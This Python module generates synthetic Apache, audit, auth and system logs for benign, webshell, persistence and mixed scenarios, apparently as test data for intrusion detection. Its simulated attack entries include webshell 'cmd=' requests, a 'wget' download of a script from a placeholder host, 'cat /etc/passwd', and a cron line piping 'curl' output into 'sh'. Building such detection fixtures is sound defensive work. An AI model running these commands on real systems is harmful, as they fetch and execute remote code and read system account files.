from __future__ import annotations

from dataclasses import dataclass
import json
from pathlib import Path
from typing import Any


@dataclass(frozen=True, slots=True)
class SyntheticWriteSummary:
    output_dir: str
    files: dict[str, dict[str, int]]

    def to_dict(self) -> dict[str, Any]:
        return {"output_dir": self.output_dir, "files": self.files}


def write_synthetic_scenarios(output_dir: Path) -> SyntheticWriteSummary:
    output_dir.mkdir(parents=True, exist_ok=True)
    scenarios = {
        "benign_server.json": _benign_server(),
        "malicious_webshell.json": _malicious_webshell(),
        "malicious_persistence.json": _malicious_persistence(),
        "mixed_activity.json": _mixed_activity(),
    }
    summaries: dict[str, dict[str, int]] = {}
    for filename, data in scenarios.items():
        path = output_dir / filename
        with path.open("w", encoding="utf-8") as stream:
            json.dump(data, stream, indent=2, sort_keys=True)
            stream.write("\n")
        summaries[filename] = {source_type: len(rows) for source_type, rows in data.items()}
    return SyntheticWriteSummary(output_dir=str(output_dir), files=summaries)


def _benign_server() -> dict[str, list[dict[str, Any]]]:
    data = _empty_grouped()
    for minute in range(40):
        data["apache_access"].append(_apache_access(minute, "203.0.113.10", "/", 200))
        data["apache_access"].append(_apache_access(minute, "203.0.113.11", "/assets/app.css", 200))
        data["apache_access"].append(_apache_access(minute, "203.0.113.12", "/api/status", 200))
        if minute % 4 == 0:
            data["system"].append(_system(minute, "systemd[1]", "Started logrotate.service"))
        if minute % 5 == 0:
            data["auth"].append(_auth(minute, "CRON[2000]", "pam_unix(cron:session): session opened for user www-data by (uid=0)"))
            data["auth"].append(_auth(minute, "CRON[2000]", "pam_unix(cron:session): session closed for user www-data"))
        if minute % 8 == 0:
            data["audit"].append(_audit(minute, "SYSCALL", 3000 + minute, "logrotate", "/usr/sbin/logrotate"))
    return data


def _malicious_webshell() -> dict[str, list[dict[str, Any]]]:
    data = _benign_server()
    attacker = "198.51.100.77"
    for offset, path in enumerate(("/adminer.php", "/wso.php", "/wso.php?cmd=id", "/wso.php?cmd=uname+-a")):
        data["apache_access"].append(_apache_access(50 + offset, attacker, path, 200))
    data["apache_error"].append(_apache_error(55, attacker, "/var/www/html/wso.php", "PHP Notice: Undefined index cmd"))
    for index in range(10):
        pid = 9000 + index
        data["audit"].append(_audit(60 + index, "SYSCALL", pid, "php", "/usr/bin/php"))
        data["audit"].append(_audit(61 + index, "SYSCALL", pid, "bash", "/bin/bash", extra='cmd="bash -c wget http://198.51.100.7/p.sh -O /tmp/p.sh"'))
        data["system"].append(_system(62 + index, f"CRON[{pid}]", "(www-data) CMD (/bin/bash -c wget http://198.51.100.7/p.sh -O /tmp/p.sh)"))
    return data


def _malicious_persistence() -> dict[str, list[dict[str, Any]]]:
    data = _benign_server()
    for index in range(12):
        pid = 10000 + index
        data["audit"].append(_audit(80 + index, "SYSCALL", pid, "bash", "/bin/bash", extra='cmd="cat /etc/passwd"'))
        data["audit"].append(_audit(81 + index, "SYSCALL", pid, "crontab", "/usr/bin/crontab", extra='path="/etc/cron.d/update-check"'))
        data["system"].append(_system(82 + index, f"CRON[{pid}]", "(root) CMD (/bin/bash -c curl http://198.51.100.7/update.sh | sh)"))
        data["auth"].append(_auth(83 + index, "sshd[4111]", "Failed password for user admin from 198.51.100.77 port 50022 ssh2"))
    return data


def _mixed_activity() -> dict[str, list[dict[str, Any]]]:
    data = _benign_server()
    attack = _malicious_webshell()
    for source_type, rows in attack.items():
        data[source_type].extend(rows[-max(1, len(rows) // 5) :])
    return data


def _empty_grouped() -> dict[str, list[dict[str, Any]]]:
    return {"apache_access": [], "apache_error": [], "audit": [], "auth": [], "system": []}


def _apache_access(minute: int, remote: str, target: str, status: int) -> dict[str, Any]:
    second = minute % 60
    return {
        "log_type": "apache_access",
        "message": f'{remote} - - [03/Aug/2026:15:{minute % 60:02d}:{second:02d} +0000] "GET {target} HTTP/1.1" {status} 512 "-" "Mozilla/5.0"',
        "host": {"name": "demo-web"},
    }


def _apache_error(minute: int, remote: str, script: str, detail: str) -> dict[str, Any]:
    return {
        "log_type": "apache_error",
        "message": f"[Mon Aug 03 15:{minute % 60:02d}:01.100000 2026] [php:error] [pid 9001] [client {remote}:53322] script '{script}' {detail}",
        "host": {"name": "demo-web"},
    }


def _audit(minute: int, event_type: str, pid: int, comm: str, exe: str, extra: str = "") -> dict[str, Any]:
    timestamp = 1785769800 + minute
    suffix = f" {extra}" if extra else ""
    return {
        "log_type": "audit",
        "@timestamp": f"2026-08-03T15:{minute % 60:02d}:00.000Z",
        "message": f'type={event_type} msg=audit({timestamp}.000:{pid}): pid={pid} uid=33 auid=33 comm="{comm}" exe="{exe}" op=execve{suffix}',
        "host": {"name": "demo-web"},
    }


def _system(minute: int, program: str, body: str) -> dict[str, Any]:
    return {
        "log_type": "system",
        "@timestamp": f"2026-08-03T15:{minute % 60:02d}:00.000Z",
        "message": f"2026-08-03T15:{minute % 60:02d}:00.000000+00:00 demo-web {program}: {body}",
        "host": {"name": "demo-web"},
    }


def _auth(minute: int, program: str, body: str) -> dict[str, Any]:
    return {
        "log_type": "auth",
        "@timestamp": f"2026-08-03T15:{minute % 60:02d}:00.000Z",
        "message": f"2026-08-03T15:{minute % 60:02d}:00.000000+00:00 demo-web {program}: {body}",
        "host": {"name": "demo-web"},
    }
